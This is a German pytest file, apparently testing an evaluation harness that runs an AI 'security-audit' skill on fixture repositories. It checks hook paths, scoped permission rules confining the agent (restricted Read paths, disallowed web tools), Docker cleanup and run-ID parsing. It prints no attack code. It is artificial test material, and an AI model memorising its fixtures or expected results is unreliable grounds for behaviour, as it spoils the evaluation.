    assert a["prompt"].startswith("Du bist ein unabhängiger Prüfer.") and "name:" not in a["prompt"].split("\n")[0]
    assert "---" not in a["prompt"].split("\n")[0] and a["prompt"] == a["prompt"].strip()
    with pytest.raises(ValueError):
        run_eval.agents_json("kein Frontmatter")


HOOK_ALT = "$HOME/.claude/skills/auto-feature/"


def _repo_wurzel():
    return os.path.realpath(os.path.dirname(SKILL))


def _temp_skill_md(tmp_path, monkeypatch):
    """Text der `SKILL.md`, die `temp_repo_anlegen` ins Temp-Repo legt (der Weg, den das Eval nimmt)."""
    monkeypatch.setattr(tempfile, "tempdir", os.path.realpath(tmp_path))
    wurzel, repo = run_eval.temp_repo_anlegen("fixture-web", SKILL, False)
    try:
        with open(os.path.join(repo, ".claude", "skills", run_eval.SKILL_NAME, "SKILL.md"), encoding="utf-8") as f:
            return f.read()
    finally:
        shutil.rmtree(wurzel, ignore_errors=True)


def test_agents_json_mit_hooks():
    """TF4-D6: Ohne `hooks` im `--agents`-Wert liefe das Eval ohne die Hooks des echten Audits (Subagenten ohne NS-Regeln)."""
    pfad = os.path.join(os.path.dirname(SKILL), "agents", "opus-xhigh.md")
    with open(pfad, encoding="utf-8") as f:
        md = f.read()
    kopf = md.split("\n---\n")[0]
    matcher_datei = re.findall(r'^    - matcher: "([^"]+)"$', kopf, re.M)
    befehle_datei = re.findall(r"^          command: '(.+)'$", kopf, re.M)
    ausfall_datei = re.findall(r"^          onFailure: (\w+)$", kopf, re.M)
    zeit_datei = [int(x) for x in re.findall(r"^          timeout: (\d+)$", kopf, re.M)]
    assert matcher_datei and len(befehle_datei) == len(matcher_datei) + 1            # alle PreToolUse-Matcher plus Stop
    assert len(ausfall_datei) == len(befehle_datei) - 1 and len(zeit_datei) == len(befehle_datei)        # Stop hat kein onFailure
    for repo in ("/w/repo", None):
        a = json.loads(run_eval.agents_json(md, repo) if repo else run_eval.agents_json(md))["opus-xhigh"]
        wurzel = repo or _repo_wurzel()
        hooks = a["hooks"]
        assert set(hooks) == {"PreToolUse", "Stop"}
        assert [e["matcher"] for e in hooks["PreToolUse"]] == matcher_datei
        assert "matcher" not in hooks["Stop"][0]
        alle = [h for e in hooks["PreToolUse"] + hooks["Stop"] for h in e["hooks"]]
        assert [h["command"] for h in alle] == [b.replace(HOOK_ALT, wurzel + "/auto-feature/") for b in befehle_datei]
        assert all(h["command"].startswith(f'/usr/bin/python3 "{wurzel}/auto-feature/hooks/subagent.py" ') and "$HOME" not in h["command"] for h in alle)
        assert [h["onFailure"] for h in alle if "onFailure" in h] == ausfall_datei and [h["timeout"] for h in alle] == zeit_datei
    # Ein Hook-Befehl ohne den alten Pfad zeigte woandershin: kein stilles Durchreichen
    schlecht = md.replace(HOOK_ALT + "hooks/subagent.py", "/anderswo/hooks/subagent.py", 1)
    with pytest.raises(ValueError):
        run_eval.agents_json(schlecht)


def test_skill_kopie_mit_worktree_hooks(tmp_path, monkeypatch):
    """TF4-D6: Die Skill-Kopie im Temp-Repo (`temp_repo_anlegen`) zeigt mit Frontmatter, Start-, Setze- und Endbefehlen auf
    `<repo>/auto-feature/`; sonst liefe das Eval vor dem Merge gegen `main` (ohne Audit-Modi, Exit 2 bei jedem Werkzeug)."""
    text = _temp_skill_md(tmp_path, monkeypatch)
    with open(os.path.join(SKILL, "SKILL.md"), encoding="utf-8") as f:
        quelle = f.read()
    wurzel = _repo_wurzel()
    marke = f'/usr/bin/python3 "{wurzel}/auto-feature/hooks/marke.py"'
    assert HOOK_ALT not in text and "$HOME/.claude/skills/auto-feature" not in text
    assert text.startswith("---\nname: security-audit-eval\n")
    # Zählung am Quelltext, nicht an Wunschzahlen: jeder Befehl der Quelle ist umgeschrieben
    enden = quelle.count('"$HOME/.claude/skills/auto-feature/hooks/marke.py" ende security-audit')
    assert enden > 0 and text.count(f'{marke} ende security-audit ${{CLAUDE_SESSION_ID}}') == enden
    assert text.count(f'{marke} start security-audit ${{CLAUDE_SESSION_ID}} <<\'NS_ARGUMENTE\'\n${{CLAUDE_SKILL_DIR}}\n$ARGUMENTS\nNS_ARGUMENTE\n') == 1
    assert text.count(f"{marke} setze security-audit ${{CLAUDE_SESSION_ID}} ausgabe '<ausgabe_ordner>'") == 1
    assert text.count(f"{marke} setze security-audit ${{CLAUDE_SESSION_ID}} arbeitskopie '<arbeitskopie>'") == 1
    befehle = re.findall(r"^          command: '(.+)'$", text.split("\n---\n")[0], re.M)
    quell_befehle = re.findall(r"^          command: '(.+)'$", quelle.split("\n---\n")[0], re.M)
    assert befehle and befehle == [b.replace(HOOK_ALT, wurzel + "/auto-feature/") for b in quell_befehle]
    assert all(b.startswith(f'/usr/bin/python3 "{wurzel}/auto-feature/hooks/hauptsession.py" security-audit ') for b in befehle)
    assert os.path.isfile(os.path.join(wurzel, "auto-feature", "hooks", "marke.py"))


def test_erlaubte_regeln_mit_marke_py(tmp_path, monkeypatch):
    """TF4-D6: Start, Setze und Ende von `marke.py` sind in der umgeschriebenen Form freigegeben, nur für `security-audit`.
    Ein verweigerter Start legte eine schwache Marke an (`NS-MARKE` sperrte jedes Read)."""
    skill, home, aus = "/tmp/x/.claude/skills/security-audit-eval", "/Users/test", "/tmp/x/ausgabe"
    wurzel = _repo_wurzel()
    marke = f'/usr/bin/python3 "{wurzel}/auto-feature/hooks/marke.py"'
    erwartet = [f"Bash({marke} {u} security-audit:*)" for u in ("start", "setze", "ende")]
    regeln = run_eval.erlaubte_regeln(skill, aus, home)
    assert [r for r in regeln if "marke.py" in r] == erwartet
    assert [r for r in run_eval.erlaubte_regeln(skill, aus, home, hook_repo="/w/r") if "marke.py" in r] == [
        f'Bash(/usr/bin/python3 "/w/r/auto-feature/hooks/marke.py" {u} security-audit:*)' for u in ("start", "setze", "ende")]
    # Gegenprobe an der Skill-Kopie des Temp-Repos: jede Befehlszeile mit marke.py fällt unter genau eine dieser Präfixregeln
    text = _temp_skill_md(tmp_path, monkeypatch)
    zeilen = [z.strip() for z in text.splitlines() if z.strip().startswith("/usr/bin/python3 ") and "marke.py" in z]
    assert {z.split()[2] for z in zeilen} == {"start", "setze", "ende"}
    praefixe = [r[len("Bash("):-len(":*)")] for r in regeln if "marke.py" in r]
    for z in zeilen:
        assert len([p for p in praefixe if z.startswith(p + " ")]) == 1, z
    # kein anderer Skill, kein anderer Unterbefehl, kein anderer Pfad
    for fremd in (f"{marke} start auto-feature x", f"{marke} setze other x ausgabe '/x'", f"{marke} ende x",
                  f'/usr/bin/python3 "/etc/auto-feature/hooks/marke.py" start security-audit x'):
        assert not any(fremd.startswith(p + " ") for p in praefixe), fremd


def test_agents_json_blockskalar():
    md = ("---\nname: x\ndescription: >\n  Erste Zeile\n  zweite Zeile.\n\n  Absatz.\nmodel: opus\n"
          "effort: xhigh\n---\n\nPrompt-Text.\n")
    a = json.loads(run_eval.agents_json(md))["opus-xhigh"]
    assert a["description"] == "Erste Zeile zweite Zeile.\nAbsatz." and a["model"] == "opus" and a["effort"] == "xhigh"
    assert a["prompt"] == "Prompt-Text."
    md = "---\ndescription: |-\n  Zeile A\n  Zeile B\neffort: high\n---\nx"
    a = json.loads(run_eval.agents_json(md))["opus-xhigh"]
    assert a["description"] == "Zeile A\nZeile B" and a["effort"] == "high" and a["model"] == "opus"


def test_temp_repo_globales_exclude(tmp_path, monkeypatch):
    """M-5: Ein globales Exclude `.env*` darf `.env.production` und `.env.example` nicht aus dem Commit halten."""
    home = tmp_path / "home"
    home.mkdir()
    (home / "excludes").write_text(".env*\n")
    (home / ".gitconfig").write_text(f"[core]\n\texcludesFile = {home / 'excludes'}\n")
    monkeypatch.setenv("HOME", str(home))
    monkeypatch.setenv("XDG_CONFIG_HOME", str(home / "xdg"))
    monkeypatch.setattr(tempfile, "tempdir", os.path.realpath(tmp_path))
    wurzel, repo = run_eval.temp_repo_anlegen("fixture-web", SKILL, False)
    try:
        r = subprocess.run(["git", "-C", repo, "ls-tree", "-r", "--name-only", "HEAD"], capture_output=True, text=True)
        dateien = r.stdout.split()
        assert ".env.production" in dateien and ".env.example" in dateien
        assert not [d for d in dateien if d.startswith(".claude/")]
        st = subprocess.run(["git", "-C", repo, "status", "--porcelain"], capture_output=True, text=True)
        assert st.stdout == ""
    finally:
        shutil.rmtree(wurzel, ignore_errors=True)


@pytest.mark.parametrize("art", sorted(run_eval.PROMPTS))
def test_eval_prompt_und_kontext_auf_dem_temp_repo_r2_1(tmp_path, monkeypatch, art):
    """R2-1: Der Eval-Skill liegt unter `.claude/skills/` des Temp-Repos; `bericht.py kontext` bricht ohne den Schalter mit Exit 3
    ab. Beide Prompts tragen den Schalter, und mit ihm läuft `kontext` auf dem von `temp_repo_anlegen` gebauten Repo durch."""
    home = tmp_path / "home"
    home.mkdir()
    monkeypatch.setenv("HOME", str(home))
    monkeypatch.setattr(tempfile, "tempdir", os.path.realpath(tmp_path))
    wurzel, repo = run_eval.temp_repo_anlegen("fixture-web", SKILL, False)
    try:
        kontext = [sys.executable, "-I", os.path.join(SKILL, "scripts", "bericht.py"), "kontext", "--repo", repo]
        env = dict(os.environ, HOME=str(home), SECURITY_AUDIT_AUSGABE=str(tmp_path / "ausgabe"))
        ohne = subprocess.run(kontext, capture_output=True, text=True, env=env)
        assert ohne.returncode == 3 and ".claude/skills" in ohne.stderr, (ohne.returncode, ohne.stderr)
        assert run_eval.SCHALTER in run_eval.PROMPTS[art]
        schalter = ["--repo-konfig-geprueft"] if run_eval.SCHALTER in run_eval.PROMPTS[art].split() or \
            run_eval.SCHALTER in re.findall(r"[\w-]+", run_eval.PROMPTS[art]) else []
        mit = subprocess.run(kontext + schalter, capture_output=True, text=True, env=env)
        assert mit.returncode == 0, mit.stderr
        assert json.loads(mit.stdout)["repo_konfiguration"] == [".claude/skills (nur im Arbeitsbaum, nicht im geprüften Commit)"]
    finally:
        shutil.rmtree(wurzel, ignore_errors=True)


def test_temp_repo(tmp_path, monkeypatch):
    monkeypatch.setenv("HOME", str(tmp_path / "home"))
    echt = tmp_path / "echt"
    echt.mkdir()
    link = tmp_path / "link"
    link.symlink_to(echt)
    monkeypatch.setattr(tempfile, "tempdir", str(link))                # Temp-Ordner über Symlink: realpath nötig
    wurzel, repo = run_eval.temp_repo_anlegen("fixture-web", SKILL, False)
    try:
        assert wurzel == os.path.realpath(wurzel) and repo == os.path.realpath(repo)
        assert wurzel.startswith(str(echt) + os.sep)
        name = os.path.basename(wurzel)
        assert name.startswith("eval-security-audit-") and repo == os.path.join(wurzel, name)
        skill = os.path.join(repo, ".claude", "skills", "security-audit-eval")
        assert os.path.isfile(os.path.join(skill, "SKILL.md")) and not os.path.exists(os.path.join(skill, "evals"))
        with open(os.path.join(skill, "SKILL.md"), encoding="utf-8") as f:
            kopf = f.read().split("---")[1]
        assert re.search(r"^name: security-audit-eval$", kopf, re.M) and "name: security-audit\n" not in kopf
        dateien = [os.path.join(d, n) for d, _, ns in os.walk(skill) for n in ns]
        assert any(p.endswith("scripts/poc.py") for p in dateien)
        for p in dateien:
            assert not os.path.basename(p).startswith("test_") and "__pycache__" not in p and ".pytest_cache" not in p
        with open(os.path.join(SKILL, "SKILL.md"), encoding="utf-8") as f:
            assert "name: security-audit\n" in f.read()                # Quelle unverändert
        with open(os.path.join(repo, ".git", "info", "exclude"), encoding="utf-8") as f:
            assert ".claude/" in f.read().splitlines()
        assert os.path.isfile(os.path.join(repo, "package-lock.json"))
        assert not os.path.exists(os.path.join(repo, "package-lock.json.tmpl"))
        assert not os.path.exists(os.path.join(repo, "expected")) and not os.path.exists(os.path.join(repo, "evals"))
        assert os.path.isfile(os.path.join(repo, "src", "server.js"))
        porcelain = subprocess.run(["git", "-C", repo, "status", "--porcelain"], capture_output=True, text=True)
        assert porcelain.returncode == 0 and porcelain.stdout == ""
        assert subprocess.run(["git", "-C", repo, "rev-parse", "--verify", "HEAD"], capture_output=True).returncode == 0
        # weder Pfade der Erwartung noch fixture.invalid im kopierten Skill (R2-W4)
        with open(os.path.join(SKILL, "evals", "expected", "fixture-web.json"), encoding="utf-8") as f:
            erw = json.load(f)
        verboten = {d for e in erw["eintraege"] for d in e["dateien"]} | {"fixture.invalid", "/debug/sitzungen", "DEBUG_ROUTEN"}
        for p in dateien:
            with open(p, encoding="utf-8", errors="replace") as f:
                text = f.read()
            for v in verboten:
                assert v not in text, f"{v} in {p}"
            # W6: auch die Namen der Test-App `fixture-deps` (Wortanfang: `umgebungsvariable:` in poc.py ist kein `variable:`)
            for v in VERBOTENE_NAMEN_TF2:
                assert not re.search(r"(?<![A-Za-z0-9_])" + re.escape(v), text), f"{v} in {p}"
    finally:
        shutil.rmtree(wurzel, ignore_errors=True)
    wurzel2, repo2 = run_eval.temp_repo_anlegen("fixture-web", SKILL, True)
    try:
        assert not os.path.exists(os.path.join(repo2, "package-lock.json"))
        assert not os.path.exists(os.path.join(repo2, "package-lock.json.tmpl"))
    finally:
        shutil.rmtree(wurzel2, ignore_errors=True)


def _lebt(pid):
    """Nur Lebendigkeits-Probe (Signal 0), sendet nichts."""
    try:
        os.kill(pid, 0)
    except ProcessLookupError:
        return False
    return True


def _eigene_gruppe_aufraeumen(p):
    """Räumt die Gruppe eines eigenen Popen-Objekts (start_new_session=True, pgid == p.pid) ab; nie über PIDs aus Dateien."""
    if p.pid > 1 and p.pid != os.getpgrp():
        try:
            os.killpg(p.pid, signal.SIGKILL)
        except ProcessLookupError:
            pass


def test_lauf_timeout_beendet_gruppe(ev, capsys, monkeypatch):
    ev.modus("haengt")
    echtes, gestartet = run_eval._kind_starten, []

    def merken(cmd, cwd, env, stdout, stderr):
        p = echtes(cmd, cwd, env, stdout, stderr)
        if "json" not in cmd:                                          # nur den Lauf, nicht den Smoke-Test
            gestartet.append(p)
        return p

    monkeypatch.setattr(run_eval, "_kind_starten", merken)
    t0 = time.monotonic()
    assert run_eval.main(["--fixture", "fixture-web", "--timeout", "2"]) == 1
    assert time.monotonic() - t0 < 60
    (p,) = gestartet
    pid = int(ev.kind.read_text())
    for _ in range(50):
        if not _lebt(pid):
            break
        time.sleep(0.1)
    else:
        _eigene_gruppe_aufraeumen(p)                                   # nur über das eigene Popen-Objekt
        pytest.fail("Kindprozess der Gruppe lebt noch")
    ergebnis = json.loads(capsys.readouterr().out)
    assert ergebnis["ok"] is False and ergebnis["lauf"]["timeout"] is True
    assert ev.temp_ordner()                                            # bei Exit ≠ 0 bleibt das Temp-Verzeichnis


def test_lauf_ok_und_aufruf(ev, capsys, monkeypatch):
    monkeypatch.setenv("OLDPWD", "/davor")
    ev.modus("bericht")
    assert run_eval.main(["--fixture", "fixture-web", "--ohne", "a,b", "--prompt-art", "text"]) == 0
    ergebnis = json.loads(capsys.readouterr().out)
    assert ergebnis["ok"] is True and set(ergebnis["dod"]) == DOD_WEB
    assert all(d["ok"] for d in ergebnis["dod"].values())
    assert ev.temp_ordner() == []                                      # nach Exit 0 ohne --behalten entfernt
    smoke, lauf = ev.aufrufe(smoke=True), ev.aufrufe(smoke=False)
    assert len(smoke) == 1 and len(lauf) == 1
    a = lauf[0]["args"]
    assert a[0] == "-p" and a[1] == "Nutze den Skill security-audit-eval auf diesem Repo mit dem Schalter repo-konfig-geprueft."
    assert smoke[0]["args"][:2] == ["-p", "Antworte nur mit ok."]

    def wert(args, opt):
        return args[args.index(opt) + 1]

    def liste(args, opt):
        i, ende = args.index(opt) + 1, []
        while i < len(args) and not args[i].startswith("--"):
            ende.append(args[i])
            i += 1
        return ende

    for args in (smoke[0]["args"], a):                                 # gleiche Optionen im Smoke-Test und im Lauf
        assert wert(args, "--permission-mode") == "acceptEdits"
        assert wert(args, "--setting-sources") == "project,local" and "--strict-mcp-config" in args
        assert json.loads(wert(args, "--agents"))["opus-xhigh"]["effort"] == "xhigh"
        assert os.path.isabs(wert(args, "--add-dir")) and wert(args, "--add-dir").endswith("/ausgabe")
        assert liste(args, "--disallowedTools") == ["WebFetch,WebSearch"]
    assert wert(a, "--output-format") == "stream-json" and "--verbose" in a
    assert wert(a, "--tools") == "Read,Glob,Grep,Write,Edit,Agent,Skill,Bash,TodoWrite,ToolSearch"
    regeln = liste(a, "--allowedTools")
    assert "Bash(ls *)" in regeln and any(r.startswith("Bash(python3 -I ") and r.endswith("/scripts/poc.py *)") for r in regeln)
    assert wert(smoke[0]["args"], "--tools") == ""                     # Smoke-Test ohne Werkzeuge
    assert "--allowedTools" not in smoke[0]["args"]
    env = lauf[0]["env"]
    assert env["SECURITY_AUDIT_OHNE"] == "a,b" and env["SECURITY_AUDIT_AUSGABE"] == wert(a, "--add-dir")
    assert env["CLAUDE_CODE_PRINT_BG_WAIT_CEILING_MS"] == "0"
    assert os.path.basename(lauf[0]["cwd"]).startswith("eval-security-audit-")
    assert env["PWD"] == lauf[0]["cwd"] and "OLDPWD" not in env and "OLDPWD" not in smoke[0]["env"]     # M-3
    assert smoke[0]["env"]["PWD"] == lauf[0]["cwd"]
    skill_kopie = lauf[0]["cwd"] + "/.claude/skills/security-audit-eval"
    assert "Read" not in regeln and f"Read(//{skill_kopie.lstrip('/')}/**)" in regeln                  # M-1, Härtung A7
    assert f"Read(//{lauf[0]['cwd'].lstrip('/')}/**)" not in regeln                                    # nicht das ganze Repo
    assert f"Read(//{os.path.realpath(tempfile.gettempdir()).lstrip('/')}/security-audit-*/**)" in regeln
    assert lauf[0]["cwd"].endswith(os.path.basename(lauf[0]["cwd"]) + "/" + os.path.basename(lauf[0]["cwd"]))


def test_lauf_slash_prompt_und_kindumgebung(ev, monkeypatch):
    monkeypatch.setenv("CLAUDECODE", "1")
    monkeypatch.setenv("CLAUDE_CODE_SESSION_ID", "abc")
    monkeypatch.setenv("CLAUDE_EFFORT", "max")
    ev.modus("bericht")
    assert run_eval.main(["--fixture", "fixture-web"]) == 0
    lauf = ev.aufrufe(smoke=False)[0]
    assert lauf["args"][1] == "/security-audit-eval repo-konfig-geprueft"
    for k in ("CLAUDECODE", "CLAUDE_CODE_SESSION_ID", "CLAUDE_EFFORT"):
        assert k not in lauf["env"]


def test_lauf_ohne_bericht_scheitert_und_behalten(ev, capsys):
    ev.modus("ok")                                                     # Fake-claude schreibt weder Stream noch Bericht
    assert run_eval.main(["--fixture", "fixture-web", "--behalten"]) == 1
    ergebnis = json.loads(capsys.readouterr().out)
    assert ergebnis["ok"] is False and not ergebnis["dod"]["TF1-D1"]["ok"] and not ergebnis["dod"]["TF1-D4"]["ok"]
    (ordner,) = ev.temp_ordner()
    assert os.path.isfile(os.path.join(tempfile.tempdir, ordner, "ergebnis.json"))
    ev.modus("bericht")
    assert run_eval.main(["--fixture", "fixture-web", "--behalten"]) == 0
    assert len(ev.temp_ordner()) == 2                                  # --behalten auch nach Exit 0


def test_docker_vorpruefung_exit_5(ev, capsys):
    ev.docker_state.write_text(json.dumps({"container": ["security-audit-0a1b2c3d-p1-app", "andere"],
                                           "netze": [], "images": []}))
    assert run_eval.main(["--fixture", "fixture-web"]) == 5
    assert "security-audit-0a1b2c3d-p1-app" in capsys.readouterr().err
    assert ev.aufrufe() == [] and ev.temp_ordner() == []               # nichts gestartet, nichts angelegt
    ev.docker_state.write_text(json.dumps({"kaputt": True, "container": [], "netze": [], "images": []}))
    assert run_eval.main(["--fixture", "fixture-web"]) == 5            # nicht lesbar zählt als nicht leer


def test_smoke_test_gescheitert_exit_6(ev, capsys):
    ev.modus("smoke_fehler")
    assert run_eval.main(["--fixture", "fixture-web"]) == 6
    assert "Smoke-Test" in capsys.readouterr().err
    assert len(ev.aufrufe()) == 1 and ev.aufrufe()[0]["smoke"] is True


def test_docker_rest_wird_gemeldet_und_aufgeraeumt(ev, capsys):
    ev.modus("docker_rest")
    assert run_eval.main(["--fixture", "fixture-web"]) == 1
    ergebnis = json.loads(capsys.readouterr().out)
    d7 = ergebnis["dod"]["TF1-D7"]
    assert d7["ok"] is False and any("security-audit-0a1b2c3d-p1-app" in x for x in d7["details"])
    assert not any("fremder-container" in x for x in d7["details"])    # nur Präfix security-audit-
    assert all(ergebnis["dod"][f"TF1-D{i}"]["ok"] for i in range(1, 7))
    zustand = json.loads(ev.docker_state.read_text())
    assert zustand == {"container": ["fremder-container"], "netze": [], "images": []}
    befehle = [" ".join(c) for c in ev.docker()]
    assert any(b.startswith("rm -f -v security-audit-0a1b2c3d-p1-app") and "fremder" not in b for b in befehle)
    assert "rmi -f security-audit-0a1b2c3d-app:latest" in befehle


def test_aufraeumen_entfernt_nur_ressourcen_der_eigenen_laeufe_r1_3(ev, capsys, monkeypatch):
    """R1-3: Ein parallel gestartetes echtes Audit (anderer Lauf) darf das Eval-Ende nicht abräumen; auch D7 sieht es nicht."""
    monkeypatch.setenv("FAKE_CLAUDE_FREMD", "1")
    ev.modus("docker_rest")
    assert run_eval.main(["--fixture", "fixture-web"]) == 1
    ergebnis = json.loads(capsys.readouterr().out)
    d7 = ergebnis["dod"]["TF1-D7"]
    assert d7["ok"] is False and any("security-audit-0a1b2c3d-p1-app" in x for x in d7["details"])
    assert not any("ffffffff" in x for x in d7["details"])
    zustand = json.loads(ev.docker_state.read_text())
    assert zustand == {"container": ["fremder-container", "security-audit-ffffffff-p1-app"],
                       "netze": ["security-audit-ffffffff-p1"], "images": [["security-audit-ffffffff-app", "latest"]]}
    loeschen = [" ".join(c) for c in ev.docker() if c[:1] in (["rm"], ["rmi"]) or c[:2] == ["network", "rm"]]
    assert loeschen and not any("ffffffff" in b or "fremder" in b for b in loeschen)


def test_eigene_filtert_nach_lauf_ids_r1_3():
    namen = ["security-audit-0a1b2c3d-p1-app", "security-audit-0a1b2c3d", "security-audit-0a1b2c3d9-x",
             "security-audit-ffffffff-p1", "security-audit-0a1b2c3d-app", "andere"]
    assert run_eval._eigene(namen, {"0a1b2c3d"}) == ["security-audit-0a1b2c3d-p1-app", "security-audit-0a1b2c3d",
                                                    "security-audit-0a1b2c3d-app"]
    assert run_eval._eigene(namen, set()) == []
    assert len(run_eval._eigene(namen)) == 5                          # ohne Filter: alles mit Präfix (Vorprüfung)


def test_aufraeumen_ohne_bekannte_laeufe_loescht_nichts_r1_3(ev):
    ev.docker_state.write_text(json.dumps({"container": ["security-audit-ffffffff-p1-app"], "netze": [], "images": []}))
    assert run_eval.docker_aufraeumen(set()) is True
    assert [c for c in ev.docker() if c[:1] == ["rm"]] == []


def ergebnis(i, inhalt, **kw):
    return {"type": "user", "message": {"content": [{"type": "tool_result", "tool_use_id": i, "content": inhalt, **kw}]}}


NEU = "python3 -I /skill/security-audit/scripts/poc.py neu"


def test_lauf_ids_aus_der_ausgabe_von_neu_r2_2():
    """R2-2: Eigene Läufe = Ausgabe von `poc.py neu` (über die tool_use-ID), nicht abgeschriebene `--lauf`-Texte."""
    s = [bash("n1", NEU), ergebnis("n1", "0a1b2c3d\n"),
         bash("n2", NEU), ergebnis("n2", [{"type": "text", "text": "deadbeef\n"}]),
         bash("n3", NEU), ergebnis("n3", "11111111\n", is_error=True),                 # Fehler: zählt nicht
         bash("n4", NEU), ergebnis("n4", "kein id\n"),
         bash("n5", NEU), ergebnis("n5", "22222222\n33333333\n")]                      # mehr als eine Zeile: zählt nicht
    assert auswertung.lauf_ids(s) == {"0a1b2c3d", "deadbeef"}


@pytest.mark.parametrize("befehl", [
    'echo "--lauf ffffffff"', "python3 -I /skill/security-audit/scripts/poc.py aufraeumen --lauf ffffffff",
    "python3 -I /skill/security-audit/scripts/poc.py auflisten", "L=$(python3 -I /skill/security-audit/scripts/poc.py neu)",
    "python3 -I /skill/security-audit/scripts/poc.py neu && ls", "cat /tmp/x neu", "python3 /x/scripts/poc.py neu",
])
def test_lauf_ids_fremde_id_in_anderem_befehl_zaehlt_nicht_r2_2(befehl):
    """Eine aus `auflisten` abgeschriebene oder in einem `echo` genannte fremde ID wird nicht „eigen“, auch wenn ein
    tool_result dazu eine ID enthält."""
    s = [bash("a", befehl), ergebnis("a", "ffffffff\n"), bash("b", "python3 -I /skill/security-audit/scripts/poc.py anfrage --lauf ffffffff --rolle p1 --pfad /")]
    assert auswertung.lauf_ids(s) == set()


def test_lauf_ids_mit_quotes_und_variablen_ist_unabhaengig_vom_befehlstext_r2_2():
    s = [bash("n1", NEU), ergebnis("n1", "0a1b2c3d\n"),
         bash("a", "python3 -I /skill/security-audit/scripts/poc.py anfrage --lauf \"0a1b2c3d\" --rolle p1 --pfad /"),
         bash("b", "python3 -I /skill/security-audit/scripts/poc.py aufraeumen --lauf  '0a1b2c3d'")]
    assert auswertung.lauf_ids(s) == {"0a1b2c3d"}
    assert auswertung.lauf_ids([]) == set() and auswertung.lauf_ids(None) == set()


def test_fixture_unbekannt(ev):
    assert run_eval.main(["--fixture", "gibt-es-nicht"]) == 2
    assert ev.aufrufe() == []


def test_claude_exit_ungleich_0_ist_exit_1_trotz_gruener_dod(ev, capsys, monkeypatch):
    monkeypatch.setenv("FAKE_CLAUDE_RC", "1")
    ev.modus("bericht")
    assert run_eval.main(["--fixture", "fixture-web"]) == 1
    ergebnis = json.loads(capsys.readouterr().out)
    assert all(d["ok"] for d in ergebnis["dod"].values())                # DoD grün, aber lauf_ok nicht
    assert ergebnis["ok"] is False and ergebnis["lauf"]["ok"] is False and ergebnis["lauf"]["rc"] == 1
    assert ev.temp_ordner()


def test_neue_reviews_nur_differenz(ev, capsys, monkeypatch, tmp_path):
    alt = tmp_path / "home" / ".claude" / "security-reviews" / "alt.md"
    alt.parent.mkdir(parents=True)
    alt.write_text("vorher da")
    ev.modus("bericht")
    assert run_eval.main(["--fixture", "fixture-web"]) == 0              # vorhandene Datei zählt nicht
    capsys.readouterr()
    monkeypatch.setenv("FAKE_CLAUDE_HOME_DATEIEN", "security-reviews/x/neu.md")
    assert run_eval.main(["--fixture", "fixture-web"]) == 1
    d4 = json.loads(capsys.readouterr().out)["dod"]["TF1-D4"]
    assert d4["ok"] is False and "neu.md" in " ".join(d4["details"]) and "alt.md" not in " ".join(d4["details"])


def test_neue_stats_nur_eval_ordner(ev, capsys, monkeypatch):
    ev.modus("bericht")
    monkeypatch.setenv("FAKE_CLAUDE_HOME_DATEIEN", "agent-stats/fremd/x.md")
    assert run_eval.main(["--fixture", "fixture-web"]) == 0              # fremder Ordner zählt nicht
    capsys.readouterr()
    monkeypatch.setenv("FAKE_CLAUDE_HOME_DATEIEN", "agent-stats/eval-security-audit-zzz/x.md")
    assert run_eval.main(["--fixture", "fixture-web"]) == 1
    d4 = json.loads(capsys.readouterr().out)["dod"]["TF1-D4"]
    assert d4["ok"] is False and "eval-security-audit-zzz" in " ".join(d4["details"])


def test_bericht_kein_dict_in_lauf(ev, capsys, monkeypatch, tmp_path):
    kaputt = tmp_path / "liste.json"
    kaputt.write_text("[]")
    monkeypatch.setenv("FAKE_CLAUDE_BERICHT", str(kaputt))
    ev.modus("bericht")
    assert run_eval.main(["--fixture", "fixture-web"]) == 1
    d1 = json.loads(capsys.readouterr().out)["dod"]["TF1-D1"]
    assert d1["ok"] is False and "kein Bericht" in d1["details"]


@pytest.mark.parametrize("sig,code", [(signal.SIGTERM, 143), (signal.SIGHUP, 129), (signal.SIGINT, 130)])
def test_signal_beendet_gruppe_und_raeumt_auf(ev, tmp_path, monkeypatch, sig, code):
    """I2: SIGTERM/SIGHUP an run_eval → Kindgruppe beendet, Docker aufgeräumt, Exit 128+Signal."""
    monkeypatch.setenv("FAKE_CLAUDE_MODUS", "haengt")
    monkeypatch.setenv("FAKE_CLAUDE_DOCKER_REST", "1")
    monkeypatch.setenv("TMPDIR", os.path.realpath(tmp_path / "tmp"))
    p = subprocess.Popen([sys.executable, os.path.join(HIER, "run_eval.py"), "--fixture", "fixture-web", "--timeout", "120"],
                         stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)
    try:
        for _ in range(300):
            if ev.kind.exists() and ev.kind.read_text() and \
                    "fremder-container" in ev.docker_state.read_text():
                break
            time.sleep(0.1)
        else:
            pytest.fail("Fake-claude kam nicht in den Wartezustand")
        kind = int(ev.kind.read_text())
        p.send_signal(sig)
        p.wait(timeout=60)
    finally:
        if p.poll() is None:
            p.kill()
    assert p.returncode == code
    for _ in range(50):
        if not _lebt(kind):                                            # nur Probe; der Enkel schläft höchstens 60 s
            break
        time.sleep(0.1)
    else:
        pytest.fail("Kindprozess der Gruppe lebt noch")
    assert json.loads(ev.docker_state.read_text()) == {"container": ["fremder-container"], "netze": [], "images": []}
    assert any(c[:3] == ["rm", "-f", "-v"] for c in ev.docker())


@pytest.mark.skipif(os.environ.get("SECURITY_AUDIT_EVAL") != "1", reason="echter Eval-Lauf nur mit SECURITY_AUDIT_EVAL=1")
def test_eval_fixture_web(capsys):
    assert run_eval.main(["--fixture", "fixture-web"]) == 0
    ergebnis = json.loads(capsys.readouterr().out)
    assert set(ergebnis["dod"]) == DOD_WEB
    assert all(d["ok"] for d in ergebnis["dod"].values()), ergebnis["dod"]


@pytest.mark.skipif(os.environ.get("SECURITY_AUDIT_EVAL") != "1", reason="echter Eval-Lauf nur mit SECURITY_AUDIT_EVAL=1")
def test_eval_fixture_ki(capsys):
    """K6: `run_eval.py` bleibt unverändert; `start.modell_mock` der Erwartung ist Dokumentation und Vorgabe für `test_fixture.py`.
    Genau TF1-D3 bis D7 und TF3-D1 bis D4 (Plan W3)."""
    assert run_eval.main(["--fixture", "fixture-ki"]) == 0
    ergebnis = json.loads(capsys.readouterr().out)
    assert set(ergebnis["dod"]) == {f"TF1-D{i}" for i in range(3, 8)} | {f"TF3-D{i}" for i in range(1, 5)}
    assert all(d["ok"] for d in ergebnis["dod"].values()), ergebnis["dod"]


# ------------------------------------------------------------------------------------ Härtung TF1-A5

TEILSTRING_KOEDER = ["src/routes/invoices.js:42-50", "`src/routes/invoices.js`", "src/routes/invoices.js (Zeile 42)",
